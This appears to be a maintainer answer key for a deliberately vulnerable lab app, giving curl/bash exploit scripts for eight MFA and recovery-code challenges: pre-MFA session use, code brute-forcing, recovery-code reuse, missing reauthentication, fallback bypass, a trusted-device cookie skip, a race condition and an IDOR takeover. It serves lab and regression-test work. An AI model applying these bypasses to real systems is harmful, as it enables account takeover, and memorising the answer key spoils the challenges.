# Pulsewave Analytics — Maintainer Solution Reference

Not linked from the application. For maintainers verifying challenge
quality or writing regression tests. All commands assume the app is
reachable at `http://localhost:4004`.

## MFA-B-EASY-01 — Session Usable Before MFA Verification

```bash
RESP=$(curl -si -X POST http://localhost:4004/challenges/mfa-gate-missing/api/login \
  -H 'Content-Type: application/json' -d '{"email":"nina@pulsewave.lab","password":"Nina#2024"}')
COOKIE=$(echo "$RESP" | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)

curl -s http://localhost:4004/challenges/mfa-gate-missing/dashboard-data -H "Cookie: $COOKIE"
# → 200, dashboard data, despite never calling /api/verify-code
```

## MFA-B-EASY-02 — No Rate Limiting on MFA Code

```bash
PENDING=$(curl -s -X POST http://localhost:4004/challenges/mfa-brute/api/login \
  -H 'Content-Type: application/json' -d '{"email":"nina@pulsewave.lab","password":"Nina#2024"}' | jq -r .pendingId)

for i in $(seq -w 0 9999); do
  R=$(curl -s -o /dev/null -w "%{http_code}" -X POST http://localhost:4004/challenges/mfa-brute/api/verify-code \
    -H 'Content-Type: application/json' -d "{\"pendingId\":\"$PENDING\",\"code\":\"$i\"}")
  [ "$R" = "200" ] && echo "hit at $i" && break
done
```

## MFA-B-MED-01 — Recovery Code Reusable After Use

```bash
CODE=$(curl -s http://localhost:4004/challenges/recovery-reuse/api/debug-code | jq -r .code)
curl -s -X POST http://localhost:4004/challenges/recovery-reuse/api/login-with-recovery-code \
  -H 'Content-Type: application/json' -d "{\"email\":\"nina@pulsewave.lab\",\"code\":\"$CODE\"}"
curl -s -X POST http://localhost:4004/challenges/recovery-reuse/api/login-with-recovery-code \
  -H 'Content-Type: application/json' -d "{\"email\":\"nina@pulsewave.lab\",\"code\":\"$CODE\"}"
# → 200 both times
```

## MFA-B-MED-02 — Recovery Codes Regenerable Without Reauthentication

```bash
RESP=$(curl -si -X POST http://localhost:4004/challenges/recovery-no-reauth/api/login \
  -H 'Content-Type: application/json' -d '{"email":"owner@pulsewave.lab","password":"Owner#2024"}')
COOKIE=$(echo "$RESP" | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)

CODES=$(curl -s -X POST http://localhost:4004/challenges/recovery-no-reauth/api/regenerate-recovery-codes \
  -H "Cookie: $COOKIE" | jq -r '.codes[0]')

curl -s -X POST http://localhost:4004/challenges/recovery-no-reauth/api/login-with-recovery-code \
  -H 'Content-Type: application/json' -d "{\"email\":\"owner@pulsewave.lab\",\"code\":\"$CODES\"}"
# → 200
```

## MFA-B-HARD-01 — Insecure Fallback Bypasses Both Factors

```bash
RESP=$(curl -s -X POST http://localhost:4004/challenges/insecure-fallback/api/start \
  -H 'Content-Type: application/json' -d '{"email":"owner@pulsewave.lab"}')
FLOW=$(echo "$RESP" | jq -r .flowId); CODE=$(echo "$RESP" | jq -r .code)

curl -s -X POST http://localhost:4004/challenges/insecure-fallback/api/confirm \
  -H 'Content-Type: application/json' -d "{\"flowId\":\"$FLOW\",\"code\":\"$CODE\"}"
# → 200, no password ever submitted
```

## MFA-B-HARD-02 — Trusted-Device MFA Skip via a Guessable Value

```bash
curl -s -X POST http://localhost:4004/challenges/trusted-device-skip/api/login \
  -H 'Content-Type: application/json' -H 'Cookie: trusted_device=1' \
  -d '{"email":"nina@pulsewave.lab","password":"Nina#2024"}'
# → {"ok":true,"mfaSkipped":true}  (nina is user id 1, seeded first)
```

## MFA-B-EXPERT-01 — MFA Code Replay via Verify/Consume Race

```bash
RESP=$(curl -s -X POST http://localhost:4004/challenges/mfa-replay-race/api/login \
  -H 'Content-Type: application/json' -d '{"email":"nina@pulsewave.lab","password":"Nina#2024"}')
PENDING=$(echo "$RESP" | jq -r .pendingId); CODE=$(echo "$RESP" | jq -r .code)

curl -s -X POST http://localhost:4004/challenges/mfa-replay-race/api/verify-code \
  -H 'Content-Type: application/json' -d "{\"pendingId\":\"$PENDING\",\"code\":\"$CODE\"}" &
curl -s -X POST http://localhost:4004/challenges/mfa-replay-race/api/verify-code \
  -H 'Content-Type: application/json' -d "{\"pendingId\":\"$PENDING\",\"code\":\"$CODE\"}" &
wait
# both should return {"ok":true}, consumedCount reaching 2
```

## MFA-B-EXPERT-02 — Recovery-Code Regeneration IDOR

```bash
RESP=$(curl -si -X POST http://localhost:4004/challenges/recovery-idor/api/login \
  -H 'Content-Type: application/json' -d '{"email":"nina@pulsewave.lab","password":"Nina#2024"}')
COOKIE=$(echo "$RESP" | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)

CODE=$(curl -s -X POST http://localhost:4004/challenges/recovery-idor/api/regenerate-for \
  -H "Cookie: $COOKIE" -H 'Content-Type: application/json' \
  -d '{"targetEmail":"owner@pulsewave.lab"}' | jq -r '.codes[0]')

curl -s -X POST http://localhost:4004/challenges/recovery-idor/api/login-with-recovery-code \
  -H 'Content-Type: application/json' -d "{\"email\":\"owner@pulsewave.lab\",\"code\":\"$CODE\"}"
# → 200, full takeover of owner@pulsewave.lab from nina's own session
```

---

All eight exploit paths above are exercised automatically by
`tests/regression/pulsewave-analytics.test.mjs` at the repository root.
